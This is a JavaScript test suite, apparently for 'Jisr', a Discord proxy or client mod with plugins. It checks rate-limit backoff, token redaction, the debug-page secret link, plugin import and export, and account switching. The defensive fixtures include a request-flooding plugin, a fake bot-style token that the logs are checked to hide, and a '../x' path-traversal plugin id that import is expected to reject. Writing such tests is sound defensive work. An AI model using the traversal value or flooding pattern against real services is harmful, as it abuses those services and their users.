  await j.api('GET', '/users/@me'); await j.panel('toggle', { id: 'game-activity-toggle', on: true }); const toggle = await until('its button', async () => (await buttons()).find(b => b.plugin === 'game-activity-toggle' && b.place === 'account')); await j.panel('press', { plugin: 'game-activity-toggle', button: toggle.id }); await until('hidden', () => j.server.requests.some(r => r.method === 'PATCH' && r.path.endsWith('/settings-proto/1')));
});
run('the open channel stays known, however much the other servers write', { plugins: ['voice-download'], config: { enabled: {} } }, async j => {
  const g = await j.gateway(), page = `/channels/${TEXT}/messages`, asked = () => j.server.requests.filter(r => r.method === 'GET' && r.url.includes(page)).length;
  j.server.routes[`GET ${page}`] = () => [200, [{ id: '500', channel_id: TEXT, content: '', attachments: [{ filename: 'v.ogg', content_type: 'audio/ogg', url: 'https://cdn.x/v.ogg' }], author: FRIEND }]];
  const row = async () => (await j.panel('belongs', { plugin: 'voice-download', button: 'message-menu', target: { channel: TEXT, message: '500' } })).yes;
  await j.api('GET', page + '?limit=50'); const before = asked();
  await j.panel('toggle', { id: 'voice-download', on: true }); assert.equal(await row(), true, 'turned on after the channel was opened'); assert.equal(asked(), before + 1);
  await j.panel('toggle', { id: 'voice-download', on: false }); await j.panel('toggle', { id: 'voice-download', on: true }); assert.equal(asked(), before + 1, 'known already');
  for (let i = 0; i < 600; i++) g.server.dispatch('MESSAGE_CREATE', { id: String(1000 + i), channel_id: VOICE2, guild_id: GUILD, author: FRIEND, content: 'x', flags: 0 });
  await g.wait('MESSAGE_CREATE', d => d.id === '1599'); assert.equal(await row(), true, 'still there after 600 messages elsewhere');
  g.server.dispatch('MESSAGE_UPDATE', { id: '500', channel_id: TEXT, attachments: [] }); await g.wait('MESSAGE_UPDATE'); await sleep(50); assert.equal(await row(), false, 'edited');
});
for (const [plugins, name0] of [[[], 'Jisr Makers'], [['arabic'], 'صانعي جسر']]) run(`who made Jisr has a badge: ${name0}`, { plugins }, async j => {
  const profile = id => { j.server.routes[`GET /users/${id}/profile`] = () => [200, { user: { id, username: 'x' }, badges: [{ id: 'premium', description: 'Nitro', icon: 'a' }], bio: 'مرحبا' }]; return j.api('GET', `/users/${id}/profile?with_mutual_guilds=true`); };
  for (const [id, badge, name, file] of ['815634782419025920', '1439321434433388817', '780385670183125034', '574019606948085770'].map(id => [id, 'jisr_makers', name0, 'makers'])) {
    const p = (await profile(id)).json(); assert.deepEqual(p.badges.map(b => b.id), [badge, 'premium']); assert.equal(p.badges[0].description, name); assert.equal(p.bio, 'مرحبا');
    const at = new URL(p.badges[0].icon_src), png = await j.load(at.host, at.pathname); assert.match(png.head, /^HTTP\/1.1 200[^]*image\/png/i); assert.ok(png.body.equals(fs.readFileSync(new URL(`../assets/${file}.png`, import.meta.url))));
  }
  assert.deepEqual((await profile(FRIEND.id)).json().badges.map(b => b.id), ['premium'], 'nobody else');
  assert.ok(!j.server.requests.some(r => /makers|supporter/.test(r.path)), 'Discord hears nothing of the picture');
});
run('other sites go straight through', {}, async j => {
  const s = net.createServer(c => c.once('data', d => c.end('got ' + d))); await new Promise(r => s.listen(0, '127.0.0.1', r));
  const c = await j.connect(`127.0.0.1:${s.address().port}`); c.write('raw'); assert.equal(await new Promise(r => c.once('data', d => r(d.toString()))), 'got raw'); s.close();
});
const keeper = `// @version 1\n// @permissions db\njisr.plugin({ commands: [{ name: 'keep', run: async () => { await jisr.db.exec('CREATE TABLE IF NOT EXISTS t (id TEXT PRIMARY KEY, n)'); await jisr.db.run('INSERT INTO t VALUES (?, ?) ON CONFLICT DO UPDATE SET n = n + 1', ['a', 1]); return JSON.stringify(await jisr.db.all('SELECT * FROM t')); } }] });`;
run('a plugin has a database of its own, which stays', { extra: { one: keeper, two: keeper.replaceAll("'keep'", "'other'"), three: keeper.replace('permissions db', 'permissions gateway').replaceAll("'keep'", "'without'") } }, async j => {
  const g = await j.gateway(), say = async text => { g.events.length = 0; await j.api('POST', `/channels/${TEXT}/messages`, { content: text }); return (await g.wait('MESSAGE_CREATE', d => d.flags === 64)).d.content; };
  assert.equal(await say('//keep'), '[{"id":"a","n":1}]'); assert.equal(await say('//other'), '[{"id":"a","n":1}]', 'not the same one'); await j.panel('toggle', { id: 'one', on: false }); await j.panel('toggle', { id: 'one', on: true });
  assert.equal(await say('//keep'), '[{"id":"a","n":2}]', 'it is still there'); assert.match(await say('//without'), /permissions db/); assert.ok(fs.existsSync(j.at('data/jisr/storage/one.sqlite')));
});
run('Debug Dev shows plugins, errors and the sound, and only to whoever has its link', { extra: { bad: `// @version 1\n// @permissions gateway\njisr.plugin({ start() { console.error("it broke <b>here</b>"); console.log("MTAwMDAwMDAwMDAwMDAwMDAx.GabcdE.abcdefghijklmnopqrstuvwxyz0123456789ab"); } });` } }, async j => {
  const dir = j.at('.local/state/discord-phoenix/logs'), at = new Date().toISOString(), line = o => JSON.stringify({ v: 1, timestamp: at, level: 'INFO', target: 't', fields: {}, ...o }) + '\n'; fs.mkdirSync(dir, { recursive: true });
  const stats = { outbound: { audio: { packetsEncoded: 5, packetsSent: 100, packetsLost: 1, mediaBitrate: 64000 } }, inbound: [{ userId: FRIEND.id, audio: { packetsReceived: 7 } }], details: { connectionId: 1, captureDevice: 'mic', processing: { automaticGainControl: true } } };
  fs.writeFileSync(dir + '/discord-desktop.log', line({ message: 'fine' }) + line({ level: 'WARN', message: 'again' }) + line({ level: 'WARN', message: 'again', fields: { n: 2 } }) + line({ message: 'capture chain: built', fields: { chain_channels: 'Some(2)', chain_rate_hz: 'Some(48000)' } }) + line({ target: 'libdiscord_voice::rust_engine::stats', message: JSON.stringify(stats) }));
  await j.gateway(); const url = new URL((await j.panel('debug', {})).url), look = url.hash.slice(1), get = (path, headers = {}) => fetch(url.origin + path, { headers });
  assert.notEqual(look, j.saved.key); const page = await get('/debug'); assert.equal(page.status, 200); assert.match(page.headers.get('content-security-policy'), /default-src 'none'/); assert.ok(!(await page.text()).includes(look));
  for (const path of ['/debug.js', '/debug.css']) assert.equal((await get(path)).status, 200);
  assert.equal((await get('/api/debug-data')).status, 401); assert.equal((await get('/api/debug-data', { 'x-jisr-look': 'wrong' })).status, 401); assert.equal((await get('/api/state', { 'x-jisr-key': look })).status, 401, 'it opens nothing else');
  const d = await (await get('/api/debug-data', { 'x-jisr-look': look })).json(), all = JSON.stringify(d); assert.ok(d.plugins.find(p => p.id === 'bad').running); assert.ok(d.log.some(l => l.level === 'error' && l.text.includes('it broke')));
  assert.deepEqual(d.lines.map(l => l.level), ['INFO', 'WARN', 'WARN', 'INFO', 'INFO'], 'all of it'); assert.deepEqual((await (await get('/api/debug-data?since=5', { 'x-jisr-look': look })).json()).lines, []); fs.appendFileSync(dir + '/discord-desktop.log', line({ message: 'MTAwMDAwMDAwMDAwMDAwMDAx.GabcdE.abcdefghijklmnopqrstuvwxyz0123456789ab' }) + line({ message: 'new' })); const fresh = (await (await get('/api/debug-data?since=5', { 'x-jisr-look': look })).json()).lines; assert.equal(fresh.length, 2); assert.ok(!JSON.stringify(fresh).includes('GabcdE')); assert.equal(fresh[1].text, 'new');
  assert.ok(!all.includes('GabcdE') && !all.includes('secret-token')); assert.deepEqual(d.problems.map(p => [p.text, p.count, p.more]), [['again', 2, 'n=2']]); assert.equal(d.capture.channels, 2);
  assert.deepEqual([d.voice[0].call, d.voice[0].microphone, d.voice[0].people[0].name, d.voice[0].people[0].packets], [true, 'mic', 'Friend', 7]); assert.ok(d.usage.jisr.memory > 1e6);
});

// Discord flagged people who use Jisr, and plugins went on asking while it said to wait
run('plugins slow down, stop when Discord says so, and what was sent is written down without ids', { extra: { flood: `// @version 1\n// @permissions gateway rest\nlet n = 0;\njisr.plugin({ events: { TYPING_START: (d) => void jisr.rest.patch("/guilds/" + d.guild_id + "/members/" + d.user_id, {}).then((r) => console.log("answer " + r.status)), CHANNEL_PINS_UPDATE: () => { for (let i = 0; i < 9; i++) jisr.send(4, { guild_id: "1", channel_id: String(i), self_mute: false, self_deaf: false }); } } });` } }, async j => {
  const g = await j.gateway(); await j.api('GET', '/users/@me'); await sleep(200); const asked = guild => j.server.requests.filter(r => r.method === 'PATCH' && r.path.includes(guild)).length, A = '200000000000000011', B = '200000000000000012', who = '100000000000000077', poke = guild => g.server.dispatch('TYPING_START', { guild_id: guild, user_id: who, channel_id: '5' });
  j.server.routes[`PATCH /guilds/${A}/members/${who}`] = () => [429, '{"message":"You are being rate limited.","retry_after":7}', { 'content-type': 'application/json', 'retry-after': '7', 'x-ratelimit-bucket': 'b' }]; j.server.routes[`PATCH /guilds/${B}/members/${who}`] = () => [200, {}];
  poke(A); await until('told to wait', () => asked(A) === 1); await sleep(150); for (let i = 0; i < 3; i++) poke(A); await sleep(1200); assert.equal(asked(A), 1, 'it waits, all of it');
  poke(B); await sleep(900); assert.equal(asked(B), 0, 'everywhere, as it is one account');
  j.server.routes[`PATCH /guilds/${A}/members/${who}`] = () => [200, {}]; await until('and goes on after', () => asked(A) > 1 && asked(B) === 1, 20000);
  // Of nine voice states a few go at once, and then the newest one. What the user does goes before it
  const ops = () => j.server.sent.filter(m => m.op === 4).map(m => m.d.channel_id); g.server.dispatch('CHANNEL_PINS_UPDATE', { channel_id: '5' }); await until('some', () => ops().length > 0); await sleep(300); assert.ok(ops().length <= 5, 'not all nine'); await until('the newest', () => ops().at(-1) === '8'); await sleep(3300); assert.ok(ops().length <= 6 && ops().at(-1) === '8', `${ops()}`);
  g.server.dispatch('CHANNEL_PINS_UPDATE', { channel_id: '5' }); await sleep(300); g.json({ op: 4, d: { guild_id: null, channel_id: null, self_mute: false, self_deaf: false } }); await sleep(3500); assert.equal(ops().at(-1), null, 'the user hung up, and stays out');
  await j.api('POST', '/invites/SeCrEt', {}); const log = await until('the log', () => { const all = fs.readFileSync(j.at('data/jisr/sent.log'), 'utf8'); return /invites/.test(all) && all; });
  assert.match(log, /flood: PATCH \/guilds\/:id\/members\/:id: 200 after/); assert.match(log, /Discord: POST \/invites\/:x: \d+/); assert.ok(!/\d{15}|SeCrEt|token/.test(log), log);
});
run('after a stop one tries first, and each refusal in a row makes the wait longer', { extra: { flood: `// @version 1\n// @permissions gateway rest\njisr.plugin({ events: { TYPING_START: () => { for (let i = 0; i < 5; i++) void jisr.rest.put("/channels/1/pins/" + i, {}).catch(() => {}); } } });` } }, async j => {
  const g = await j.gateway(), at = []; await j.api('GET', '/users/@me'); let open = false; for (let i = 0; i < 5; i++) j.server.routes['PUT /channels/1/pins/' + i] = () => (at.push(Date.now()), open ? [200, {}] : [429, '{"retry_after":1}', { 'content-type': 'application/json', 'retry-after': '1', 'x-ratelimit-bucket': 'b' }]);
  g.server.dispatch('TYPING_START', { channel_id: '5', user_id: FRIEND.id }); await until('refused', () => at.length > 0); await sleep(500); const first = at.length, all = at.at(-1); await until('one tries', () => at.length > first, 20000); await sleep(400); assert.equal(at.length, first + 1, 'only one'); assert.ok(at.at(-1) - all >= 990);
  open = true; await until('then the others', () => at.length >= first + 3, 40000); assert.ok(at[first + 1] - at[first] >= 1900, 'longer each time');
});
test.describe('gateway', { concurrency: 4 }, () => { for (const [name, body] of suite) test(name, body); });

test('plugins go out as JSON and come back in on another computer', async () => {
  const code = "// @version 1.0.0\njisr.plugin({ settings: { word: { type: 'text', title: 'Word', default: 'a' } } });";
  const a = await start({ plugins: ['no-track', 'custom-commands'], config: { settings: { 'custom-commands': { tags: 'hi = hello' }, 'member-count': { x: 1 } } } }); let list;
  try {
    await a.panel('upload', { name: 'mine.js', code, info: '{"name":"Mine (x)"}' }); await a.panel('toggle', { id: 'mine', on: true }); await a.panel('setting', { id: 'mine', key: 'word', value: 'b' });
    const said = await a.panel('share', {}); list = said.list; assert.equal(said.count, 3); assert.equal(list.jisr, 1);
    assert.deepEqual(list.plugins.map(p => p.id), ['custom-commands', 'mine', 'no-track']); assert.deepEqual(list.plugins[0].settings, { tags: 'hi = hello' });
    assert.equal(list.plugins[1].code, code); assert.deepEqual(list.plugins[1].settings, { word: 'b' }); assert.equal(list.plugins[2].code, undefined, 'one of Jisr\'s is only named');
  } finally { await a.stop(); }
  const b = await start({ plugins: ['no-track', 'custom-commands', 'view-raw'], config: { enabled: { 'view-raw': true, 'no-track': false, 'custom-commands': false }, settings: { 'custom-commands': { other: 'kept' } } } });
  try {
    const now = async () => Object.fromEntries((await b.panel('state')).plugins.map(p => [p.id, p.on])), saved = () => JSON.parse(fs.readFileSync(b.at('config/jisr/config.json')));
    const full = { ...list, plugins: [...list.plugins, { id: 'gone' }, { id: '../x', code }, { id: 'no-track', code }] }, before = saved();
    const ask = await b.panel('take', { list: full }); assert.equal(ask.title, 'Import these plugins?'); assert.match(ask.text, /with their settings \(2\): .*\nAdded, .*\(1\): Mine x\nNot available here \(1\): gone$/); assert.deepEqual(saved(), before, 'asking changes nothing');
    assert.deepEqual(await b.panel('take', { list: full, sure: true }), { status: 200, on: 2, added: 1, missing: ['gone'] });
    assert.deepEqual(await now(), { 'custom-commands': true, mine: false, 'no-track': true, 'view-raw': true }, 'code from a file waits for the user, and the rest is left alone');
    assert.deepEqual(saved().settings, { 'custom-commands': { other: 'kept', tags: 'hi = hello' }, mine: { word: 'b' } });
    await b.panel('toggle', { id: 'mine', on: true }); assert.equal((await b.panel('state')).plugins.find(p => p.id === 'mine').values.word, 'b');
    await b.panel('take', { list: { jisr: 1, plugins: [{ id: 'mine', code: code + '//other' }] }, sure: true }); assert.equal(fs.readFileSync(b.at('config/jisr/plugins/mine.js'), 'utf8'), code, 'what is here is never written over');
    assert.match((await b.panel('take', { list: { plugins: [] } })).error, /not a list of Jisr plugins/); assert.match((await b.panel('take', { list: { jisr: 2, plugins: [] } })).error, /newer Jisr/); assert.match((await b.panel('take', { list: { jisr: 1, plugins: [{ id: 'gone' }] } })).error, /no plugin that works here/);
  } finally { await b.stop(); }
});

test('names that start with Arabic reach Phoenix with marks, and nobody else', async () => {
  const j = await start({ installed: true, plugins: ['message-logger'] });
  try {
    const g = await j.gateway(), L = '\u200e', author = { ...FRIEND, global_name: 'لولو' };
    g.server.dispatch('MESSAGE_CREATE', { id: '901', channel_id: TEXT, guild_id: GUILD, author, member: { nick: 'روقينا', roles: [] }, content: 'اخرس', type: 0, flags: 0, attachments: [], embeds: [], mentions: [] });
    const { d } = await g.wait('MESSAGE_CREATE', d => d.id === '901');
    assert.deepEqual([d.author.global_name, d.member.nick, d.author.username, d.content], [`${L}لولو${L}`, `${L}روقينا${L}`, 'friend', 'اخرس']);
    j.server.routes[`GET /channels/${TEXT}/messages`] = () => [200, [{ id: '900', channel_id: TEXT, author, content: 'x', type: 0 }]];
    const page = await (await j.api('GET', `/channels/${TEXT}/messages?limit=50`)).json();
    assert.equal(page.find(m => m.id === '900').author.global_name, `${L}لولو${L}`);
    for (const path of ['/users/@me', `/guilds/${GUILD}/members/@me`]) {
      await j.api('PATCH', path, { nick: `${L}لولو${L}`, global_name: `${L}ليل` });
      assert.deepEqual(j.server.requests.at(-1).body, { nick: 'لولو', global_name: 'ليل' }, path);
    }
  } finally { await j.stop(); }
});

const PROBE = `// @version 1
// @permissions gateway rest
const me = () => jisr.state.me()?.username, note = (what) => jisr.storage.set('log', [...(jisr.storage.get('log') ?? []), what]);
jisr.plugin({ events: { TYPING_START: (d) => note(me() + ' heard ' + d.user_id) }, send: { 3: (d) => ({ ...d, status: 'idle' }) },
  commands: [{ name: 'try', async run() { const r = await jisr.rest.get('/users/@me/settings-proto/1'); jisr.send(4, { guild_id: null, channel_id: null, by: me() }); note(me() + ' asked, ' + jisr.state.guilds().length + ' servers, voice ' + !!jisr.state.voice('${FRIEND.id}')); } }],
  start() { note('start ' + me()); }, stop() { note('stop ' + me()); } });`;
test('two accounts at once: plugins live in the one in front, and move with it', async () => {
  const j = await start({ installed: true, extra: { probe: PROBE } }), file = () => { try { return JSON.parse(fs.readFileSync(j.at('data/jisr/storage/probe.json'))).log ?? []; } catch { return []; } };
  const said = what => until('says ' + what, () => file().includes(what), 9000).catch(err => { throw new Error(err.message + ' in ' + JSON.stringify(file())); }), asked = () => j.server.requests.filter(r => r.path.endsWith('/settings-proto/1')).at(-1)?.headers.authorization;
  try {
    j.front(ME.id); await sleep(600);
    // The other one signs in first, and also last asks for something. Neither puts it in front
    const two = await j.gateway('zstd-stream', 'second-token'), one = await j.gateway(); await j.api('GET', '/users/@me'); await j.api('GET', '/users/@me', undefined, { authorization: 'second-token' });
    const [s1, s2] = [one.server, two.server], op4 = s => j.server.sent.filter(m => m.op === 4).at(-1), type = (s, id) => s.dispatch('TYPING_START', { channel_id: TEXT, user_id: id, timestamp: 1 }), run = () => j.api('POST', `/channels/${TEXT}/messages`, { content: '//try' }, { authorization: file().filter(l => /^start/.test(l)).at(-1).endsWith('second') ? 'second-token' : 'secret-token' });
    type(s2, '22'); type(s1, '11'); await said('jisr_test heard 11'); await two.wait('TYPING_START'); assert.ok(!file().some(l => / 22$/.test(l)), 'the one behind is not heard, but Phoenix got it');
    await run(); await said('jisr_test asked, 1 servers, voice false'); assert.equal(asked(), 'secret-token'); assert.equal(op4().d.by, 'jisr_test');
    one.json({ op: 3, d: { status: 'online', since: 0, activities: [], afk: false } }); await until('changed', () => j.server.sent.some(m => m.op === 3 && m.d.status === 'idle'));
    two.json({ op: 3, d: { status: 'dnd', since: 0, activities: [], afk: false } }); await until('as it was', () => j.server.sent.some(m => m.op === 3 && m.d.status === 'dnd'));
    j.front(SECOND.id); await said('start second'); const log = file(); assert.ok(log.lastIndexOf('stop jisr_test') >= 0 && log.lastIndexOf('stop jisr_test') < log.indexOf('start second'), 'ended in the first account, then started in the second');
    await until('the status is given back', () => j.server.sent.filter(m => m.op === 3).some(m => m.d.status === 'online'));
    type(s1, '33'); type(s2, '44'); await said('second heard 44'); assert.ok(!file().some(l => / 33$/.test(l)));
    // What comes for the one behind is still remembered
    s1.dispatch('VOICE_STATE_UPDATE', { user_id: FRIEND.id, guild_id: GUILD, channel_id: VOICE, session_id: 'f' }); await one.wait('VOICE_STATE_UPDATE');
    await run(); await said('second asked, 2 servers, voice false'); assert.equal(asked(), 'second-token'); assert.equal(op4().d.by, 'second');
    j.front(ME.id); await until('back', () => file().filter(l => l === 'start jisr_test').length >= 1 && file().at(-1) === 'start jisr_test', 9000); await run(); await said('jisr_test asked, 1 servers, voice true'); assert.equal(asked(), 'secret-token');
  } finally { await j.stop(); }
});

test('what a plugin asks before the sign-in waits for it, and still holds no token', async () => {
  const code = `// @version 1.0.0
// @permissions rest
jisr.plugin({ start() {
  jisr.rest.get('/users/@me/guilds').then((r) => console.log('LATE ' + JSON.stringify(r)), (e) => console.log('LATE failed ' + e.message));
  jisr.rest.post('/channels/1/messages', { content: 'x' }).then(() => console.log('POSTED'), (e) => console.log('NOT POSTED ' + e.message));
} });`;
  const j = await start({ extra: { early: code } });
  try {
    const said = async (re) => (await j.panel('state')).log.map((l) => l.text).find((t) => re.test(t));
    await until('no writing before it', () => said(/NOT POSTED .*not signed in yet/)); await sleep(600); assert.equal(await said(/LATE/), undefined);
    j.server.routes['GET /users/@me/guilds'] = (r) => [200, [{ id: '1', name: `my ${r.headers.authorization}`, token: r.headers.authorization }]];
    await j.api('GET', '/users/@me'); const late = await until('the answer', () => said(/LATE/)); assert.match(late, /hidden-by-jisr/); assert.ok(!late.includes('secret-token'), late);
  } finally { await j.stop(); }
});
